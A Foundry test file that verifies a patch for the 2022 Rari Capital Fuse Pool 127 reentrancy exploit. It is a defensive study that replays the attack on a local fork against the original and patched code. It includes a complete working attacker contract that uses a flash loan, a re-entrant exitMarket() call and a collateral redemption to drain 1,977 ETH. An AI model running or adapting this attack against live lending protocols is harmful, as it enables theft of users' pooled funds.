// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Rari Capital Fuse exploit (Pool 127, 30 Apr 2022).
//
// The fix (patch/fix.diff): CToken.borrowFresh() writes accountBorrows[borrower] and
// totalBorrows BEFORE doTransferOut() sends the borrowed ETH, instead of after (the
// borrowFresh() hunk of Rari's "reentrancy fix", Rari-Capital/compound-protocol PR #9).
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain CEtherDelegate's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode. It is etched over the CEtherDelegate implementation that the fETH-127 proxy
// delegatecalls into.
//
// Run offline: _shared/run_poc.sh 2022-04-Rari_exp --match-path test/Rari_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IFErc20 {
    function accrueInterest() external returns (uint256);
    function mint(uint256) external returns (uint256);
    function redeemUnderlying(uint256) external returns (uint256);
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IFEther {
    function accrueInterest() external returns (uint256);
    function borrow(uint256) external returns (uint256);
    function repayBorrow() external payable;
    function borrowBalanceStored(address) external view returns (uint256);
    function totalBorrows() external view returns (uint256);
}

interface IFuseComptroller {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
    function exitMarket(address) external returns (uint256);
    function checkMembership(address account, address cToken) external view returns (bool);
}

interface IBalancerVaultMin {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

IERC20Min constant USDC = IERC20Min(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IFEther constant FETH_127 = IFEther(0x26267e41CeCa7C8E0f143554Af707336f27Fa051);
IFErc20 constant FUSDC_127 = IFErc20(0xEbE0d1cb6A0b8569929e062d67bfbC07608f0A47);
IFuseComptroller constant COMPTROLLER = IFuseComptroller(0x3f2D1BC6D02522dbcdb216b2e75eDDdAFE04B16F);
IBalancerVaultMin constant VAULT = IBalancerVaultMin(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
address constant CETHER_DELEGATE = 0xd77E28A1b9a9cFe1fc2EEE70E391C05d25853cbF; // fETH-127 logic

/// The DeFiHackLabs attack from test/Rari_exp.sol (the inline `ContractTest` flow), moved
/// into its own contract so it can run against both versions. Same calls, same amounts.
contract RariAttacker {
    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 150_000_000 * 10 ** 6;
        VAULT.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        USDC.approve(address(FUSDC_127), type(uint256).max);
        FUSDC_127.accrueInterest();
        FUSDC_127.mint(15_000_000_000_000);

        address[] memory ctokens = new address[](1);
        ctokens[0] = address(FUSDC_127);
        COMPTROLLER.enterMarkets(ctokens);

        FETH_127.borrow(1977 ether);

        FUSDC_127.approve(address(FUSDC_127), type(uint256).max);
        FUSDC_127.redeemUnderlying(15_000_000_000_000);

        USDC.transfer(address(VAULT), USDC.balanceOf(address(this)));
    }

    // The borrowed ETH lands here; leave the collateral market before the borrow is booked.
    receive() external payable {
        COMPTROLLER.exitMarket(address(FUSDC_127));
    }
}

contract RariPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd77e28a1b9a9cfe1fc2eee70e391c05d25853cbf.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_684_813);
        vm.label(address(FETH_127), "fETH-127");
        vm.label(address(FUSDC_127), "fUSDC-127");
        vm.label(address(COMPTROLLER), "Pool127Comptroller");
        vm.label(CETHER_DELEGATE, "CEtherDelegate");
    }

    function _applyPatch() internal {
        vm.etch(CETHER_DELEGATE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack walks away with the pool's 1,977 ETH and
    /// leaves an unbacked 1,977 ETH debt behind (the USDC collateral went back to Balancer).
    function test_vulnerable_borrowWithoutCollateralDrainsPool() public {
        uint256 poolBefore = address(FETH_127).balance;
        RariAttacker attacker = new RariAttacker();
        attacker.run();

        emit log_named_decimal_uint("vulnerable: fETH-127 ETH before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: fETH-127 ETH after", address(FETH_127).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker debt", FETH_127.borrowBalanceStored(address(attacker)), 18);
        emit log_named_uint("vulnerable: attacker fUSDC collateral", FUSDC_127.balanceOf(address(attacker)));

        assertEq(address(attacker).balance, 1977 ether, "attacker keeps the borrowed ETH");
        assertEq(address(FETH_127).balance, poolBefore - 1977 ether, "pool drained");
        assertFalse(COMPTROLLER.checkMembership(address(attacker), address(FUSDC_127)), "collateral market exited");
        assertEq(FUSDC_127.balanceOf(address(attacker)), 0, "collateral redeemed: the debt is unbacked");
    }

    /// The patched code: the same attack reverts (the collateral stays locked, so the flash
    /// loan cannot be repaid) and fETH-127 keeps its ETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = address(FETH_127).balance;
        RariAttacker attacker = new RariAttacker();

        vm.expectRevert(bytes("BAL#515")); // INVALID_POST_LOAN_BALANCE: the 15M USDC is still in fUSDC-127
        attacker.run();

        emit log_named_decimal_uint("patched: fETH-127 ETH before", poolBefore, 18);
        emit log_named_decimal_uint("patched: fETH-127 ETH after", address(FETH_127).balance, 18);
        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        assertEq(address(FETH_127).balance, poolBefore, "pool keeps its ETH");
        assertEq(address(attacker).balance, 0, "attacker gets nothing");
        assertEq(FETH_127.borrowBalanceStored(address(attacker)), 0, "no debt left behind");
    }

    /// Without the flash-loan unwind, the re-entrant exitMarket() is now refused: the borrow
    /// is already booked when the ETH arrives, so the collateral stays in the market and
    /// cannot be redeemed.
    function test_patched_reentrantExitMarketRefused() public {
        _applyPatch();
        ReentrantBorrower b = new ReentrantBorrower();
        deal(address(USDC), address(b), 15_000_000e6);
        b.supplyAndBorrow(15_000_000e6, 1977 ether);

        emit log_named_uint("patched: exitMarket() result inside receive()", b.exitResult());
        emit log_named_uint("patched: redeemUnderlying() result", b.redeemResult());
        assertGt(b.exitResult(), 0, "exitMarket rejected during the callback");
        assertTrue(COMPTROLLER.checkMembership(address(b), address(FUSDC_127)), "collateral still in market");
        assertGt(b.redeemResult(), 0, "redeem of the collateral rejected");
        assertEq(USDC.balanceOf(address(b)), 0, "USDC stays in fUSDC-127");
        assertEq(FETH_127.borrowBalanceStored(address(b)), 1977 ether, "debt recorded and fully backed");
    }

    /// Honest flow on the patched code: supply USDC, borrow ETH, repay, exit and withdraw.
    function test_patched_borrowRepayStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDC), alice, 1_000_000e6);
        FETH_127.accrueInterest(); // same block: borrow() accrues nothing more
        uint256 totalBorrowsBefore = FETH_127.totalBorrows();

        vm.startPrank(alice);
        USDC.approve(address(FUSDC_127), type(uint256).max);
        assertEq(FUSDC_127.mint(1_000_000e6), 0, "mint");
        address[] memory ctokens = new address[](1);
        ctokens[0] = address(FUSDC_127);
        COMPTROLLER.enterMarkets(ctokens);

        assertEq(FETH_127.borrow(10 ether), 0, "borrow");
        assertEq(alice.balance, 10 ether, "alice received the ETH");
        assertEq(FETH_127.borrowBalanceStored(alice), 10 ether, "debt recorded");
        assertEq(FETH_127.totalBorrows(), totalBorrowsBefore + 10 ether, "totalBorrows updated");
        assertGt(COMPTROLLER.exitMarket(address(FUSDC_127)), 0, "cannot exit while in debt");

        FETH_127.repayBorrow{value: 10 ether}();
        assertEq(FETH_127.borrowBalanceStored(alice), 0, "debt repaid");
        assertEq(COMPTROLLER.exitMarket(address(FUSDC_127)), 0, "exit after repay");
        assertEq(FUSDC_127.redeemUnderlying(1_000_000e6), 0, "redeem");
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice USDC after round trip", USDC.balanceOf(alice), 6);
        assertEq(USDC.balanceOf(alice), 1_000_000e6, "alice gets her USDC back");
    }
}

/// A borrower that tries the exploit's re-entrant exitMarket() without the flash loan, and
/// records the error codes instead of reverting.
contract ReentrantBorrower {
    uint256 public exitResult;
    uint256 public redeemResult;

    function supplyAndBorrow(uint256 usdcAmount, uint256 ethAmount) external {
        USDC.approve(address(FUSDC_127), type(uint256).max);
        require(FUSDC_127.mint(usdcAmount) == 0, "mint");
        address[] memory ctokens = new address[](1);
        ctokens[0] = address(FUSDC_127);
        COMPTROLLER.enterMarkets(ctokens);
        require(FETH_127.borrow(ethAmount) == 0, "borrow");
        redeemResult = FUSDC_127.redeemUnderlying(usdcAmount);
    }

    receive() external payable {
        exitResult = COMPTROLLER.exitMarket(address(FUSDC_127));
    }
}
